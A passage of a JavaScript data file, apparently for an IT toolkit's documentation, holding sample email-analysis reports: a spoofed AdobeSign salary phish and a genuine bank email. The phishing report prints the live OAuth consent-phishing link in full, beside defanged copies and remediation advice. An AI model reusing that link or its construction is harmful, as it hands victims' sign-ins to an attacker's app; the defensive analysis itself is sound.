  { id: 'D', letter: 'D:', name: 'OS', sub: '476 GB · NTFS · BitLocker', bitlocker: true, windows: 'Windows 11 Pro 24H2 · WORKSTATION-01' },
  { id: 'F', letter: 'F:', name: 'Data', sub: '931 GB · NTFS', bitlocker: false, windows: '' },
  { id: 'E', letter: 'E:', name: 'IT-TOOLKIT', sub: '238 GB · exFAT · this tool', tool: true }
];
var O_STEPS = ['Finding Windows on the drive', 'Copying event logs and registry hives', 'Searching for files deleted in the period (read-only)', 'Listing security software from the registry and folders', 'Copying app usage, Prefetch and tasks', 'Copying browser history files', 'Running the offline IT health check', 'Writing the HTML and PDF report'];

// ---------- What it checks (WHAT-IT-CHECKS.html) ----------
// ----- email check: sample reports made by the real engine (mail/tcmail.py) from test messages, names changed
var E_STEPS = ['Reading the message and its fingerprint', 'Reading the sender checks the receiving server recorded', 'Tracing the servers it passed through', 'Unwrapping every link and encoded address', 'Looking for known tricks and look-alike names'];
var E_DATA = {"phish": {"off": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:12+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – 2026_Base_Salary_Adjustment___Annual_Compensation_Update.eml", "Kind": "eml", "Bytes": 25285, "SHA256": "db66f0a72b680e816a678b27c7b090b888f6591666ebafee2d70a87a6f44aeb7"}, "Message": {"Subject": "2026 Base Salary Adjustment ñ Annual Compensation Update", "From": "AdobeSign via Northwind <sam@northwind-shelters.com>", "FromName": "AdobeSign via Northwind", "FromAddress": "sam@northwind-shelters.com", "FromDomain": "northwind-shelters.com", "To": "sam@northwind-shelters.com", "Date": "Thu, 26 Nov 2026 21:15:37 +0000"}, "Verdict": {"Level": "bad", "Label": "PHISHING – DO NOT CLICK OR SIGN IN", "Head": "This email did not come from AdobeSign via Northwind. It is a sign-in trap.", "Text": "It uses sam@northwind-shelters.com as the sender, but it was sent from 192-210-194-21-host.colocrossing.com, which is not allowed to send for northwind-shelters.com. A link opens a real sign-in page set up to hand a sign-in to an outside app."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "bad", "title": "Sending server not allowed (SPF)", "why": "northwind-shelters.com does not list 192.210.194.21 as a server that may send its mail."}, {"status": "bad", "title": "No digital signature (DKIM)", "why": "The message is not signed, so nothing proves it came from northwind-shelters.com."}, {"status": "bad", "title": "Domain policy check (DMARC)", "why": "Fails: neither SPF nor DKIM line up with the From address sam@northwind-shelters.com."}, {"status": "warn", "title": "Microsoft delivered it anyway", "why": "Microsoft's overall result says \"pass\" (compauth reason 702) even though the checks failed. That is why it reached the inbox. Set the domain's DMARC policy to reject."}, {"status": "warn", "title": "Sent to itself", "why": "From and To are both sam@northwind-shelters.com. Spoofers do this to hide the real recipient list."}, {"status": "warn", "title": "Name borrows a brand", "why": "Display name is \"AdobeSign via Northwind\", but the address is sam@northwind-shelters.com – not AdobeSign."}, {"status": "warn", "title": "Started on a rented server", "why": "192-210-194-21-host.colocrossing.com (ColoCrossing), not a mail service."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "bad", "title": "\"Review and Sign Document\" → sign-in used as a doorway", "why": "A real login.microsoftonline.com sign-in page – that is why link scanners pass it – set up to hand a sign-in to an app your organisation does not own.", "chain": [{"host": "login.microsoftonline.com", "path": "/common/oauth2/v2.0/authorize", "note": "Sign-in for app 56160fa0-533d-4422-af2d-e94c127445a0; prompt=none: signs in silently, no password box if already signed in; state decodes to sam@northwind-shelters.com; Carries another address in uri="}, {"host": "developer.salesforce.com", "path": "/dashboard/session/user/verify/step1", "note": "Address as written"}], "link": "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?state=Y29ydG5leUBlbGVtZW50YWxzaGVsdGVycy5jb20=&scope=openid&prompt=none&client_id=56160fa0-533d-4422-af2d-e94c127445a0&uri=https%253A%252F%252Fdeveloper.salesforce.com%252Fdashboard%252Fsession%252Fuser%252Fverify%252Fstep1&%255Ca3edq%250C+2e4c%250D%250A%2593bb66f835%2509%258C2979X%25BCint+Builder.Decode%250A%2509Context+%253A%253D+FlowEmail+%255B+OffsetStream+%253A=%2520Token%2509Data%2520%257C%2520Email%257Dfor%2520Stream%253A%253DPayloadBuilder+;+ValueContext+%257D+Trace%250A%2509Decode+.+SignalVector+%257B%2520Offset%257D%250Aa78c998ef06b569e%2597%25E9%252A%25CBa93627d06a07eba872664f4a92c74eae25f60308d1cad09a16e7beef0b79c03d8bd7528c4a7efc8bdb3fc053evar%252BVector-Secret%25250A%252509Decode%252B%25253B%252BBuffer%25250A%252509Encode%252B-%252BSession%25250A%252509Decode%252B%25255D%252BPayload%25250A%252509Offset%252B%25252B%252BBuilder%25250A%252509Builder%252B%252528%252BToken%25250A%252509Encode%252B.%252BKey%25250A%252509Context%252B%25257B%252BToken%25250A%25257D%25250Aelse%252BDecode%25252CBuilder%25250A%252509Stream%252B%25253A%25253D%252BHeader%25250A%252509Vector%252B%252526%252BVector%25250A%252509Payload%252B%25253D%252BBuilder%25250A%252509Value%252B%25257C%252BPayload%25250A%252509Secret%252B%25253D%252BBuffer%25250A%25257D%25250Aswitch%252BPayload%25252CSession%25250A%252509Payload%252B%252529%252BToken%25250A%252509Payload%252B%252526%252BBuilder%25250A%252509Data%252B%25257C%252BDecode%25250A%252509Secret%252B%25255B%252BStream%25250A%25257D%25250Astring%252BBody%252529Session%25250A%252509Session%252B%252528%252BTrace%25250A%252509Buffer%252B%25257B%252BSession%25250A%252509Vector%252B%25252A%252BVector%25250A%252509Context%252B%25253B%252BToken%25250A%252509Value%252B%25252A%252BData%25250A%252509Encode%252B%25253B%252BFlow%25250A%252509Trace%252B%252529%252BTrace%25250A%25257D%25250Aint%252BToken%25257CSignal%25250A%252509Header%252B%25255D%252BFlow%25250A%252509Body%252B.%252BKey%25250A%252509Vector%252B%252528%252BSignal%25250A%252509Session%252B%25252C%252BData%25250A%25257D%25250Ac2FuZGVlcEBmdmNvbS5hZQ==", "safe": "hxxps://login[.]microsoftonline[.]com/common/oauth2/v2.0/authorize?state=Y29ydG5leUBlbGVtZW50YWxzaGVsdGVycy5jb20=&scope=openid&prompt=none&client_id=56160fa0-533d-4422-af2d-e94c127445a0&uri=https%253A%252F%252Fdeveloper.salesforce.com%252Fdashboard%252Fsession%252Fuser%252Fverify%252Fstep1&%255Ca3edq%250C+2e4c%250D%250A%2593bb66f835%2509%258C2979X%25BCint+Builder.Decode%250A%2509Context+%253A%253D+FlowEmail+%255B+OffsetStream+%253A=%2520Token%2509Data%2520%257C%2520Email%257Dfor%2520Stream%253A%253DPayloadBuilder+;+ValueContext+%257D+Trace%250A%2509Decode+.+SignalVector+%257B%2520Offset%257D%250Aa78c998ef06b569e%2597%25E9%252A%25CBa93627d06a07eba872664f4a92c74eae25f60308d1cad09a16e7beef0b79c03d8bd7528c4a7efc8bdb3fc053evar%252BVector-Secret%25250A%252509Decode%252B%25253B%252BBuffer%25250A%252509Encode%252B-%252BSession%25250A%252509Decode%252B%25255D%252BPayload%25250A%252509Offset%252B%25252B%252BBuilder%25250A%252509Builder%252B%252528%252BToken%25250A%252509Encode%252B.%252BKey%25250A%252509Context%252B%25257B%252BToken%25250A%25257D%25250Aelse%252BDecode%25252CBuilder%25250A%252509Stream%252B%25253A%25253D%252BHeader%25250A%252509Vector%252B%252526%252BVector%25250A%252509Payload%252B%25253D%252BBuilder%25250A%252509Value%252B%25257C%252BPayload%25250A%252509Secret%252B%25253D%252BBuffer%25250A%25257D%25250Aswitch%252BPayload%25252CSession%25250A%252509Payload%252B%252529%252BToken%25250A%252509Payload%252B%252526%252BBuilder%25250A%252509Data%252B%25257C%252BDecode%25250A%252509Secret%252B%25255B%252BStream%25250A%25257D%25250Astring%252BBody%252529Session%25250A%252509Session%252B%252528%252BTrace%25250A%252509Buffer%252B%25257B%252BSession%25250A%252509Vector%252B%25252A%252BVector%25250A%252509Context%252B%25253B%252BToken%25250A%252509Value%252B%25252A%252BData%25250A%252509Encode%252B%25253B%252BFlow%25250A%252509Trace%252B%252529%252BTrace%25250A%25257D%25250Aint%252BToken%25257CSignal%25250A%252509Header%252B%25255D%252BFlow%25250A%252509Body%252B.%252BKey%25250A%252509Vector%252B%252528%252BSignal%25250A%252509Session%252B%25252C%252BData%25250A%25257D%25250Ac2FuZGVlcEBmdmNvbS5hZQ=="}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "content", "title": "WHAT IT ASKS FOR", "rows": [{"status": "warn", "title": "Pressure to act fast", "why": "Urgent wording is a common push to act before checking."}]}, {"id": "online", "title": "ONLINE CHECKS", "online": true, "rows": [{"status": "wait", "title": "Sending server owner and blocklists", "why": "Public blocklists and the registry record for 192.210.194.21."}, {"status": "wait", "title": "Today's mail records for northwind-shelters.com", "why": "Shows whether the DMARC policy is none, quarantine or reject."}, {"status": "wait", "title": "Age and reputation of the linked domains", "why": "salesforce.com"}]}], "Meta": [["Subject", "2026 Base Salary Adjustment ñ Annual Compensation Update"], ["From", "AdobeSign via Northwind <sam@northwind-shelters.com>"], ["To", "sam@northwind-shelters.com"], ["Return-Path", "northwind-shelters.com"], ["Sent", "Thu, 26 Nov 2026 21:15:37 +0000"], ["Message-ID", "<aa306125-68ae-44a6-b3a8-fa698903005d@MWH0EPF000C6187.namprd02.prod.outlook.com>"]], "Origin": [["First server", "192.210.194.21"], ["Its name", "[192.210.194.21]"], ["Name in DNS", "192-210-194-21-host.colocrossing.com"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Rented hosting server (ColoCrossing) – not a mail service"]], "OriginIp": "192.210.194.21", "Path": ["192.210.194.21 → MWH0EPF000C6187.mail.protection.outlook.com", "MWH0EPF000C6187.namprd02.prod.outlook.com [2603:10b6:a03:33a:cafe::92] → SJ0PR03CA0026.outlook.office365.com", "SJ0PR03CA0026.namprd03.prod.outlook.com [2603:10b6:a03:33a::31] → PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM", "PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM [2603:10b6:510:318::10] → LV8P220MB1507.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Delete it, and check whether anyone clicked: search Entra ID sign-in logs for app 56160fa0-533d-4422-af2d-e94c127445a0. If anyone did, revoke their sessions and remove the app's consent. Set the DMARC policy for northwind-shelters.com to quarantine, then reject, so mail like this is refused.", "Auth": {"spf": "fail", "dkim": "none", "dmarc": "fail", "compauth": "pass", "reason": "702", "mailfrom": "northwind-shelters.com", "dkim_d": ""}, "LinkDomains": ["salesforce.com"], "Online": null}, "on": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:12+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – 2026_Base_Salary_Adjustment___Annual_Compensation_Update.eml", "Kind": "eml", "Bytes": 25285, "SHA256": "db66f0a72b680e816a678b27c7b090b888f6591666ebafee2d70a87a6f44aeb7"}, "Message": {"Subject": "2026 Base Salary Adjustment ñ Annual Compensation Update", "From": "AdobeSign via Northwind <sam@northwind-shelters.com>", "FromName": "AdobeSign via Northwind", "FromAddress": "sam@northwind-shelters.com", "FromDomain": "northwind-shelters.com", "To": "sam@northwind-shelters.com", "Date": "Thu, 26 Nov 2026 21:15:37 +0000"}, "Verdict": {"Level": "bad", "Label": "PHISHING – DO NOT CLICK OR SIGN IN", "Head": "This email did not come from AdobeSign via Northwind. It is a sign-in trap.", "Text": "It uses sam@northwind-shelters.com as the sender, but it was sent from 192-210-194-21-host.colocrossing.com, which is not allowed to send for northwind-shelters.com. A link opens a real sign-in page set up to hand a sign-in to an outside app."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "bad", "title": "Sending server not allowed (SPF)", "why": "northwind-shelters.com does not list 192.210.194.21 as a server that may send its mail."}, {"status": "bad", "title": "No digital signature (DKIM)", "why": "The message is not signed, so nothing proves it came from northwind-shelters.com."}, {"status": "bad", "title": "Domain policy check (DMARC)", "why": "Fails: neither SPF nor DKIM line up with the From address sam@northwind-shelters.com."}, {"status": "warn", "title": "Microsoft delivered it anyway", "why": "Microsoft's overall result says \"pass\" (compauth reason 702) even though the checks failed. That is why it reached the inbox. Set the domain's DMARC policy to reject."}, {"status": "warn", "title": "Sent to itself", "why": "From and To are both sam@northwind-shelters.com. Spoofers do this to hide the real recipient list."}, {"status": "warn", "title": "Name borrows a brand", "why": "Display name is \"AdobeSign via Northwind\", but the address is sam@northwind-shelters.com – not AdobeSign."}, {"status": "warn", "title": "Started on a rented server", "why": "192-210-194-21-host.colocrossing.com (ColoCrossing), not a mail service."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "bad", "title": "\"Review and Sign Document\" → sign-in used as a doorway", "why": "A real login.microsoftonline.com sign-in page – that is why link scanners pass it – set up to hand a sign-in to an app your organisation does not own.", "chain": [{"host": "login.microsoftonline.com", "path": "/common/oauth2/v2.0/authorize", "note": "Sign-in for app 56160fa0-533d-4422-af2d-e94c127445a0; prompt=none: signs in silently, no password box if already signed in; state decodes to sam@northwind-shelters.com; Carries another address in uri="}, {"host": "developer.salesforce.com", "path": "/dashboard/session/user/verify/step1", "note": "Address as written"}], "link": "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?state=Y29ydG5leUBlbGVtZW50YWxzaGVsdGVycy5jb20=&scope=openid&prompt=none&client_id=56160fa0-533d-4422-af2d-e94c127445a0&uri=https%253A%252F%252Fdeveloper.salesforce.com%252Fdashboard%252Fsession%252Fuser%252Fverify%252Fstep1&%255Ca3edq%250C+2e4c%250D%250A%2593bb66f835%2509%258C2979X%25BCint+Builder.Decode%250A%2509Context+%253A%253D+FlowEmail+%255B+OffsetStream+%253A=%2520Token%2509Data%2520%257C%2520Email%257Dfor%2520Stream%253A%253DPayloadBuilder+;+ValueContext+%257D+Trace%250A%2509Decode+.+SignalVector+%257B%2520Offset%257D%250Aa78c998ef06b569e%2597%25E9%252A%25CBa93627d06a07eba872664f4a92c74eae25f60308d1cad09a16e7beef0b79c03d8bd7528c4a7efc8bdb3fc053evar%252BVector-Secret%25250A%252509Decode%252B%25253B%252BBuffer%25250A%252509Encode%252B-%252BSession%25250A%252509Decode%252B%25255D%252BPayload%25250A%252509Offset%252B%25252B%252BBuilder%25250A%252509Builder%252B%252528%252BToken%25250A%252509Encode%252B.%252BKey%25250A%252509Context%252B%25257B%252BToken%25250A%25257D%25250Aelse%252BDecode%25252CBuilder%25250A%252509Stream%252B%25253A%25253D%252BHeader%25250A%252509Vector%252B%252526%252BVector%25250A%252509Payload%252B%25253D%252BBuilder%25250A%252509Value%252B%25257C%252BPayload%25250A%252509Secret%252B%25253D%252BBuffer%25250A%25257D%25250Aswitch%252BPayload%25252CSession%25250A%252509Payload%252B%252529%252BToken%25250A%252509Payload%252B%252526%252BBuilder%25250A%252509Data%252B%25257C%252BDecode%25250A%252509Secret%252B%25255B%252BStream%25250A%25257D%25250Astring%252BBody%252529Session%25250A%252509Session%252B%252528%252BTrace%25250A%252509Buffer%252B%25257B%252BSession%25250A%252509Vector%252B%25252A%252BVector%25250A%252509Context%252B%25253B%252BToken%25250A%252509Value%252B%25252A%252BData%25250A%252509Encode%252B%25253B%252BFlow%25250A%252509Trace%252B%252529%252BTrace%25250A%25257D%25250Aint%252BToken%25257CSignal%25250A%252509Header%252B%25255D%252BFlow%25250A%252509Body%252B.%252BKey%25250A%252509Vector%252B%252528%252BSignal%25250A%252509Session%252B%25252C%252BData%25250A%25257D%25250Ac2FuZGVlcEBmdmNvbS5hZQ==", "safe": "hxxps://login[.]microsoftonline[.]com/common/oauth2/v2.0/authorize?state=Y29ydG5leUBlbGVtZW50YWxzaGVsdGVycy5jb20=&scope=openid&prompt=none&client_id=56160fa0-533d-4422-af2d-e94c127445a0&uri=https%253A%252F%252Fdeveloper.salesforce.com%252Fdashboard%252Fsession%252Fuser%252Fverify%252Fstep1&%255Ca3edq%250C+2e4c%250D%250A%2593bb66f835%2509%258C2979X%25BCint+Builder.Decode%250A%2509Context+%253A%253D+FlowEmail+%255B+OffsetStream+%253A=%2520Token%2509Data%2520%257C%2520Email%257Dfor%2520Stream%253A%253DPayloadBuilder+;+ValueContext+%257D+Trace%250A%2509Decode+.+SignalVector+%257B%2520Offset%257D%250Aa78c998ef06b569e%2597%25E9%252A%25CBa93627d06a07eba872664f4a92c74eae25f60308d1cad09a16e7beef0b79c03d8bd7528c4a7efc8bdb3fc053evar%252BVector-Secret%25250A%252509Decode%252B%25253B%252BBuffer%25250A%252509Encode%252B-%252BSession%25250A%252509Decode%252B%25255D%252BPayload%25250A%252509Offset%252B%25252B%252BBuilder%25250A%252509Builder%252B%252528%252BToken%25250A%252509Encode%252B.%252BKey%25250A%252509Context%252B%25257B%252BToken%25250A%25257D%25250Aelse%252BDecode%25252CBuilder%25250A%252509Stream%252B%25253A%25253D%252BHeader%25250A%252509Vector%252B%252526%252BVector%25250A%252509Payload%252B%25253D%252BBuilder%25250A%252509Value%252B%25257C%252BPayload%25250A%252509Secret%252B%25253D%252BBuffer%25250A%25257D%25250Aswitch%252BPayload%25252CSession%25250A%252509Payload%252B%252529%252BToken%25250A%252509Payload%252B%252526%252BBuilder%25250A%252509Data%252B%25257C%252BDecode%25250A%252509Secret%252B%25255B%252BStream%25250A%25257D%25250Astring%252BBody%252529Session%25250A%252509Session%252B%252528%252BTrace%25250A%252509Buffer%252B%25257B%252BSession%25250A%252509Vector%252B%25252A%252BVector%25250A%252509Context%252B%25253B%252BToken%25250A%252509Value%252B%25252A%252BData%25250A%252509Encode%252B%25253B%252BFlow%25250A%252509Trace%252B%252529%252BTrace%25250A%25257D%25250Aint%252BToken%25257CSignal%25250A%252509Header%252B%25255D%252BFlow%25250A%252509Body%252B.%252BKey%25250A%252509Vector%252B%252528%252BSignal%25250A%252509Session%252B%25252C%252BData%25250A%25257D%25250Ac2FuZGVlcEBmdmNvbS5hZQ=="}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "content", "title": "WHAT IT ASKS FOR", "rows": [{"status": "warn", "title": "Pressure to act fast", "why": "Urgent wording is a common push to act before checking."}]}, {"id": "online", "title": "ONLINE CHECKS · LOOKED UP 27 NOV 11:54", "online": true, "rows": [{"status": "bad", "title": "Sending server is blocklisted", "why": "Listed on Spamhaus ZEN and SpamCop. Owner: NETTECH-COLOCROSSING.", "when": "ONLINE 11:54"}, {"status": "warn", "title": "DMARC policy for northwind-shelters.com is \"none\"", "why": "Mail that fails the checks is still delivered. Change it to quarantine, then reject.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "SPF record for northwind-shelters.com", "why": "v=spf1 include:spf.protection.outlook.com ip4:130.131.20.250 -all", "when": "ONLINE 11:54"}, {"status": "ok", "title": "northwind-shelters.com registered 2018-03-09", "why": "8 years old.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "salesforce.com registered 1998-12-02", "why": "28 years old.", "when": "ONLINE 11:54"}]}], "Meta": [["Subject", "2026 Base Salary Adjustment ñ Annual Compensation Update"], ["From", "AdobeSign via Northwind <sam@northwind-shelters.com>"], ["To", "sam@northwind-shelters.com"], ["Return-Path", "northwind-shelters.com"], ["Sent", "Thu, 26 Nov 2026 21:15:37 +0000"], ["Message-ID", "<aa306125-68ae-44a6-b3a8-fa698903005d@MWH0EPF000C6187.namprd02.prod.outlook.com>"]], "Origin": [["First server", "192.210.194.21"], ["Its name", "[192.210.194.21]"], ["Name in DNS", "192-210-194-21-host.colocrossing.com"], ["Country", "US (Microsoft's lookup)"], ["Kind", "Rented hosting server (ColoCrossing) – not a mail service"]], "OriginIp": "192.210.194.21", "Path": ["192.210.194.21 → MWH0EPF000C6187.mail.protection.outlook.com", "MWH0EPF000C6187.namprd02.prod.outlook.com [2603:10b6:a03:33a:cafe::92] → SJ0PR03CA0026.outlook.office365.com", "SJ0PR03CA0026.namprd03.prod.outlook.com [2603:10b6:a03:33a::31] → PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM", "PH7P220MB1253.NAMP220.PROD.OUTLOOK.COM [2603:10b6:510:318::10] → LV8P220MB1507.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Delete it, and check whether anyone clicked: search Entra ID sign-in logs for app 56160fa0-533d-4422-af2d-e94c127445a0. If anyone did, revoke their sessions and remove the app's consent. Set the DMARC policy for northwind-shelters.com to quarantine, then reject, so mail like this is refused.", "Auth": {"spf": "fail", "dkim": "none", "dmarc": "fail", "compauth": "pass", "reason": "702", "mailfrom": "northwind-shelters.com", "dkim_d": ""}, "LinkDomains": ["salesforce.com"], "Online": {"When": "2026-11-27T16:54:12+00:00", "Computer": "WORKSTATION-01", "Errors": [], "Keys": []}}}, "genuine": {"off": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:14+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – Dual_Control_for_Wires-_Northwind_Entities.eml", "Kind": "eml", "Bytes": 22016, "SHA256": "1b97616ddd845f48706e5189e31a1a6e1a950de864ebc7a4864d4bf3d088d582"}, "Message": {"Subject": "Dual Control for Wires- Northwind Entities", "From": "\"Lee, Jordan\" <leej@examplebank.com>", "FromName": "Lee, Jordan", "FromAddress": "leej@examplebank.com", "FromDomain": "examplebank.com", "To": "Alex Rivera <arivera@northwind-shelters.com>", "Date": "Tue, 17 Nov 2026 16:20:37 +0000"}, "Verdict": {"Level": "ok", "Label": "GENUINE SENDER – ONE THING TO CONFIRM", "Head": "This really came from examplebank.com.", "Text": "Every sender check passes and lines up with examplebank.com. Payment emails are the ones fraudsters copy most. Confirm any change by phone on a number you already have – not one from the email. The sender is your bank's real domain; a genuine mailbox can still be taken over."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "ok", "title": "Sending server allowed (SPF)", "why": "examplebank.com lists 2603:10b6:510:43e::17 as allowed to send its mail."}, {"status": "ok", "title": "Signed by examplebank.com (DKIM)", "why": "The signature matches and the message was not changed after it was sent."}, {"status": "ok", "title": "Domain policy check (DMARC)", "why": "From, signature and sending domain line up with examplebank.com."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "ok", "title": "No links", "why": "Nothing to click."}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "content", "title": "WHAT IT ASKS FOR", "rows": [{"status": "warn", "title": "About money or payment details", "why": "Payment emails are the ones fraudsters copy most. Confirm any change by phone on a number you already have – not one from the email. The sender is your bank's real domain; a genuine mailbox can still be taken over."}]}, {"id": "online", "title": "ONLINE CHECKS", "online": true, "rows": [{"status": "wait", "title": "Sending server owner and blocklists", "why": "Public blocklists and the registry record for 2603:10b6:510:43e::17."}, {"status": "wait", "title": "Today's mail records for examplebank.com", "why": "Shows whether the DMARC policy is none, quarantine or reject."}]}], "Meta": [["Subject", "Dual Control for Wires- Northwind Entities"], ["From", "\"Lee, Jordan\" <leej@examplebank.com>"], ["To", "Alex Rivera <arivera@northwind-shelters.com>"], ["Cc", "Chris Lane <clane@northwind-group.com>, Sam Patel <sam@northwind-group.com>"], ["Return-Path", "examplebank.com"], ["Sent", "Tue, 17 Nov 2026 16:20:37 +0000"], ["Message-ID", "<PH0PR13MB99775369EA9A6B54700E7A5ABEAE7B2@PH0PR13MB997753.namprd13.prod.outlook.com>"]], "Origin": [["First server", "2603:10b6:510:43e::17"], ["Its name", "PH0PR13MB997753.namprd13.prod.outlook.com"], ["Handed to Microsoft by", "2a01:111:f403:c001::2 · mail-westusazlp170120002.outbound.protection.outlook.com"], ["Kind", "Mail service: Microsoft 365"]], "OriginIp": "2603:10b6:510:43e::17", "Path": ["PH0PR13MB997753.namprd13.prod.outlook.com → PH0PR13MB997753.namprd13.prod.outlook.com", "PH0PR13MB997753.namprd13.prod.outlook.com [2603:10b6:510:43e::17] → SJ0PR13MB5547.namprd13.prod.outlook.com", "SJ2PR03CU001.outbound.protection.outlook.com [2a01:111:f403:c001::2] → PH7PEPF00000006.mail.protection.outlook.com", "PH7PEPF00000006.namprd04.prod.outlook.com [2603:10b6:510:323:cafe::31] → PH7PR17CA0032.outlook.office365.com", "PH7PR17CA0032.namprd17.prod.outlook.com [2603:10b6:510:323::22] → DSVP220MB768010.NAMP220.PROD.OUTLOOK.COM", "DSVP220MB768010.NAMP220.PROD.OUTLOOK.COM [2603:10b6:8:37c::20] → IA4P220MB569257.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Before changing any payment setting, call the sender on a number from a statement or contract – not one from the email.", "Auth": {"spf": "pass", "dkim": "pass", "dmarc": "pass", "compauth": "pass", "reason": "100", "mailfrom": "examplebank.com", "dkim_d": "examplebank.com"}, "LinkDomains": [], "Online": null}, "on": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:14+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – Dual_Control_for_Wires-_Northwind_Entities.eml", "Kind": "eml", "Bytes": 22016, "SHA256": "1b97616ddd845f48706e5189e31a1a6e1a950de864ebc7a4864d4bf3d088d582"}, "Message": {"Subject": "Dual Control for Wires- Northwind Entities", "From": "\"Lee, Jordan\" <leej@examplebank.com>", "FromName": "Lee, Jordan", "FromAddress": "leej@examplebank.com", "FromDomain": "examplebank.com", "To": "Alex Rivera <arivera@northwind-shelters.com>", "Date": "Tue, 17 Nov 2026 16:20:37 +0000"}, "Verdict": {"Level": "ok", "Label": "GENUINE SENDER – ONE THING TO CONFIRM", "Head": "This really came from examplebank.com.", "Text": "Every sender check passes and lines up with examplebank.com. Payment emails are the ones fraudsters copy most. Confirm any change by phone on a number you already have – not one from the email. The sender is your bank's real domain; a genuine mailbox can still be taken over."}, "Sections": [{"id": "sender", "title": "DID IT REALLY COME FROM WHO IT SAYS?", "rows": [{"status": "ok", "title": "Sending server allowed (SPF)", "why": "examplebank.com lists 2603:10b6:510:43e::17 as allowed to send its mail."}, {"status": "ok", "title": "Signed by examplebank.com (DKIM)", "why": "The signature matches and the message was not changed after it was sent."}, {"status": "ok", "title": "Domain policy check (DMARC)", "why": "From, signature and sending domain line up with examplebank.com."}]}, {"id": "links", "title": "WHERE THE LINKS REALLY GO", "rows": [{"status": "ok", "title": "No links", "why": "Nothing to click."}, {"status": "ok", "title": "No attachments", "why": "Nothing to open or scan."}]}, {"id": "content", "title": "WHAT IT ASKS FOR", "rows": [{"status": "warn", "title": "About money or payment details", "why": "Payment emails are the ones fraudsters copy most. Confirm any change by phone on a number you already have – not one from the email. The sender is your bank's real domain; a genuine mailbox can still be taken over."}]}, {"id": "online", "title": "ONLINE CHECKS · LOOKED UP 27 NOV 11:54", "online": true, "rows": [{"status": "ok", "title": "Sending server not blocklisted", "why": "Not listed on the 12 blocklists that answered. Owner: Microsoft Corporation.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "DMARC policy for examplebank.com is reject", "why": "Look-alike mail from this exact domain is refused.", "when": "ONLINE 11:54"}, {"status": "ok", "title": "SPF record for examplebank.com", "why": "v=spf1 include:_spf2.examplebank.com include:_spf3.examplebank.com include:_spf4.examplebank.com exists:%{i}._spf.mta.salesforce.com include:spf.protection.outlook.com -all", "when": "ONLINE 11:54"}, {"status": "ok", "title": "examplebank.com registered 1996-02-28", "why": "30 years old.", "when": "ONLINE 11:54"}]}], "Meta": [["Subject", "Dual Control for Wires- Northwind Entities"], ["From", "\"Lee, Jordan\" <leej@examplebank.com>"], ["To", "Alex Rivera <arivera@northwind-shelters.com>"], ["Cc", "Chris Lane <clane@northwind-group.com>, Sam Patel <sam@northwind-group.com>"], ["Return-Path", "examplebank.com"], ["Sent", "Tue, 17 Nov 2026 16:20:37 +0000"], ["Message-ID", "<PH0PR13MB99775369EA9A6B54700E7A5ABEAE7B2@PH0PR13MB997753.namprd13.prod.outlook.com>"]], "Origin": [["First server", "2603:10b6:510:43e::17"], ["Its name", "PH0PR13MB997753.namprd13.prod.outlook.com"], ["Handed to Microsoft by", "2a01:111:f403:c001::2 · mail-westusazlp170120002.outbound.protection.outlook.com"], ["Kind", "Mail service: Microsoft 365"]], "OriginIp": "2603:10b6:510:43e::17", "Path": ["PH0PR13MB997753.namprd13.prod.outlook.com → PH0PR13MB997753.namprd13.prod.outlook.com", "PH0PR13MB997753.namprd13.prod.outlook.com [2603:10b6:510:43e::17] → SJ0PR13MB5547.namprd13.prod.outlook.com", "SJ2PR03CU001.outbound.protection.outlook.com [2a01:111:f403:c001::2] → PH7PEPF00000006.mail.protection.outlook.com", "PH7PEPF00000006.namprd04.prod.outlook.com [2603:10b6:510:323:cafe::31] → PH7PR17CA0032.outlook.office365.com", "PH7PR17CA0032.namprd17.prod.outlook.com [2603:10b6:510:323::22] → DSVP220MB768010.NAMP220.PROD.OUTLOOK.COM", "DSVP220MB768010.NAMP220.PROD.OUTLOOK.COM [2603:10b6:8:37c::20] → IA4P220MB569257.NAMP220.PROD.OUTLOOK.COM"], "Todo": "Before changing any payment setting, call the sender on a number from a statement or contract – not one from the email.", "Auth": {"spf": "pass", "dkim": "pass", "dmarc": "pass", "compauth": "pass", "reason": "100", "mailfrom": "examplebank.com", "dkim_d": "examplebank.com"}, "LinkDomains": [], "Online": {"When": "2026-11-27T16:54:14+00:00", "Computer": "WORKSTATION-01", "Errors": ["registry lookup for 2603:10b6:510:43e::17: HTTP Error 400: Bad Request"], "Keys": []}}}, "platform": {"off": {"Engine": "1.0.0", "Definitions": "base-2026.11.27", "CheckedOffline": "2026-11-27T16:54:15+00:00", "Computer": "WORKSTATION-01", "File": {"Name": "SAMPLE – Jordan_Rivera_shared_____with_you.eml", "Kind": 